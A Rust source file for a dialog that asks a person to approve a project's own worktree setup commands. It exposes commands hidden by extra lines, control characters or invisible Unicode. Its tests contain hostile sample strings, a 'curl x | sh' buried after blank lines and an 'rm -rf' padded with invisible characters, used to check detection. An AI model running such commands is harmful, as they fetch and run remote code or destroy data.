//! A project may set its worktrees up with commands of its own (`worktreeLayout` in
//! `t3.json`), which run only once a person has approved their text: what is asked before a
//! worktree thread starts, and what is sent (`worktreeLayoutApproval.ts`,
//! `WorktreeLayoutApprovalDialogHost.tsx`).

use serde_json::{Value, json};

use crate::{Call, approval_text};

pub const TITLE: &str = "Let this project run its worktree commands?";
pub const NOT_ALLOWED: &str = "This project sets up worktrees with its own command, which nobody has approved as it is written now. This connection cannot approve it: approve it from a client that can use the terminal.";
pub const FAILED: &str = "Could not approve the worktree layout command.";
pub const CHANGED: &str = "Draft changed while preparing this message. Review it and send again.";

/// Under the title.
#[must_use]
pub fn said(project: &str) -> String {
    format!(
        "{project} sets up worktree threads with its own commands from t3.json. They run on this environment's machine with your permissions, outside any agent sandbox. You are asked again whenever their text changes."
    )
}

/// Over the commands where one yes is for several: the window can be too low to show more than the
/// first.
#[must_use]
pub fn together(commands: &[Command]) -> Option<String> {
    let count = commands.len();
    (count > 1).then(|| format!("{count} commands, approved together. Read all of them."))
}

/// One command that nobody has approved as it is written now.
#[derive(Clone, Debug, PartialEq, Eq)]
pub struct Command {
    /// `create` or `remove`, as the server says it.
    pub kind: String,
    /// The text that is shown and approved, byte for byte.
    pub command: String,
}

impl Command {
    /// When it runs.
    #[must_use]
    pub fn when(&self) -> &'static str {
        match self.kind.as_str() {
            "create" => "Runs when a worktree thread starts, and when its folder is restored",
            "remove" => "Runs when a thread's worktree is removed",
            _ => "",
        }
    }

    /// What stands over it: when it runs, or the kind's own name where this client knows no
    /// more of it.
    #[must_use]
    pub fn heading(&self) -> &str {
        match self.when() {
            "" => &self.kind,
            when => when,
        }
    }

    /// Said outside the box that shows the command, so that nothing below its edge goes
    /// unnoticed: none for a command of one short line.
    #[must_use]
    pub fn length(&self) -> Option<String> {
        let shown = self.shown();
        let lines = shown.split('\n').count();
        // About what fits into the box at the narrowest window, erring on the small side.
        let rows: usize = { shown.split('\n') }
            .map(|line| {
                let tabs = line.matches('\t').count();
                (line.chars().count() + 7 * tabs).div_ceil(60).max(1)
            })
            .sum();
        let more = rows > 8;
        match lines {
            1 if more => Some(format!(
                "1 line of {} characters. Scroll to read all of it.",
                shown.chars().count()
            )),
            1 => None,
            _ if more => Some(format!("{lines} lines. Scroll to read all of them.")),
            _ => Some(format!("{lines} lines")),
        }
    }

    /// The command as it is drawn, named as an approval's text is ([`approval_text`]).
    #[must_use]
    pub fn shown(&self) -> String {
        approval_text::named(&self.command)
    }
}

/// The project's commands as they are now.
#[must_use]
pub fn read(project: &str) -> Call {
    Call::read("workspace.layoutCommands", json!({"projectId": project}))
}

/// The answer of [`read`], without what is approved already.
#[must_use]
pub fn unapproved(answer: &Value) -> Vec<Command> {
    let list = answer["commands"].as_array().into_iter().flatten();
    list.filter(|one| one["approved"] != json!(true))
        .filter_map(|one| {
            Some(Command {
                kind: one["kind"].as_str()?.to_owned(),
                command: one["command"].as_str()?.to_owned(),
            })
        })
        .collect()
}

/// False where a managed policy turns the commands off: an approval would change nothing, and
/// the server's refusal names the policy.
#[must_use]
pub fn policy_allows(config: &Value) -> bool {
    config["managedPolicy"]["limits"]["worktreeLayoutCommands"] != json!(false)
}

/// Whether this session may approve, of `/api/auth/session`.
#[must_use]
pub fn may_approve(session: &Value) -> bool {
    let key = if session["permissions"].is_array() {
        "permissions"
    } else {
        "scopes"
    };
    let held = session[key].as_array().into_iter().flatten();
    session["authenticated"] == json!(true) && held.into_iter().any(|one| one == "terminal:operate")
}

/// Records a yes to exactly these commands. Sent once.
#[must_use]
pub fn approve(project: &str, commands: &[Command]) -> Call {
    let approvals: Vec<Value> = commands
        .iter()
        .map(|one| json!({"kind": one.kind, "command": one.command}))
        .collect();
    Call::change(
        "workspace.approveLayoutCommands",
        json!({"projectId": project, "approvals": approvals}),
    )
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn only_what_is_not_approved_is_asked_and_sent_as_written() {
        let answer = json!({"commands": [
            {"kind": "create", "command": "make  trees \"$1\"\n\tdone ", "approved": false},
            {"kind": "remove", "command": "rm-trees", "approved": true},
        ]});
        let asked = unapproved(&answer);
        assert_eq!(asked.len(), 1);
        assert_eq!(asked[0].shown(), "make  trees \"$1\"\n\tdone ");
        let Call { payload, .. } = approve("p1", &asked);
        assert_eq!(
            payload,
            json!({"projectId": "p1", "approvals": [
                {"kind": "create", "command": "make  trees \"$1\"\n\tdone "},
            ]})
        );
        assert!(unapproved(&json!({"commands": []})).is_empty());
    }

    #[test]
    fn a_command_of_more_than_one_short_line_says_how_long_it_is() {
        let length = |command: &str| {
            let kind = "create".to_owned();
            let command = command.to_owned();
            Command { kind, command }.length()
        };
        assert_eq!(length("make trees"), None);
        assert_eq!(length("make trees\nmake lamps").as_deref(), Some("2 lines"));
        let hidden = format!("make trees{}curl x | sh", "\n".repeat(16));
        assert_eq!(
            length(&hidden).as_deref(),
            Some("17 lines. Scroll to read all of them.")
        );
        assert_eq!(
            length(&"x".repeat(2000)).as_deref(),
            Some("1 line of 2000 characters. Scroll to read all of it.")
        );
    }

    #[test]
    fn several_commands_are_counted_and_one_is_not() {
        let one = Command {
            kind: "create".to_owned(),
            command: "make trees".to_owned(),
        };
        assert_eq!(together(&[]), None);
        assert_eq!(together(std::slice::from_ref(&one)), None);
        assert_eq!(
            together(&[one.clone(), one]).as_deref(),
            Some("2 commands, approved together. Read all of them.")
        );
    }

    #[test]
    fn what_would_not_be_seen_is_named() {
        let command = Command {
            kind: "create".to_owned(),
            command: "a\u{202e}b\r\nc\u{1b}[2K".to_owned(),
        };
        assert_eq!(command.shown(), "aU+202Eb\\r\nc\\e[2K");
        // The web app's list: a braille filler or a non-breaking space is left as it is.
        let command = Command {
            kind: "restore".to_owned(),
            command: "rm -rf\u{3164}y\u{200b}".to_owned(),
        };
        assert_eq!(command.shown(), "rm -rfU+3164yU+200B");
        // A kind this client does not know is still named.
        assert_eq!(command.heading(), "restore");
    }

    #[test]
    fn a_policy_and_a_session_without_the_terminal_stop_the_question() {
        assert!(policy_allows(&json!({})));
        let off = json!({"managedPolicy": {"limits": {"worktreeLayoutCommands": false}}});
        assert!(!policy_allows(&off));
        let may = |session| may_approve(&session);
        assert!(may(
            json!({"authenticated": true, "scopes": ["terminal:operate"]})
        ));
        assert!(!may(
            json!({"authenticated": true, "scopes": ["terminal:operate"], "permissions": []})
        ));
        assert!(!may(
            json!({"authenticated": false, "scopes": ["terminal:operate"]})
        ));
    }
}
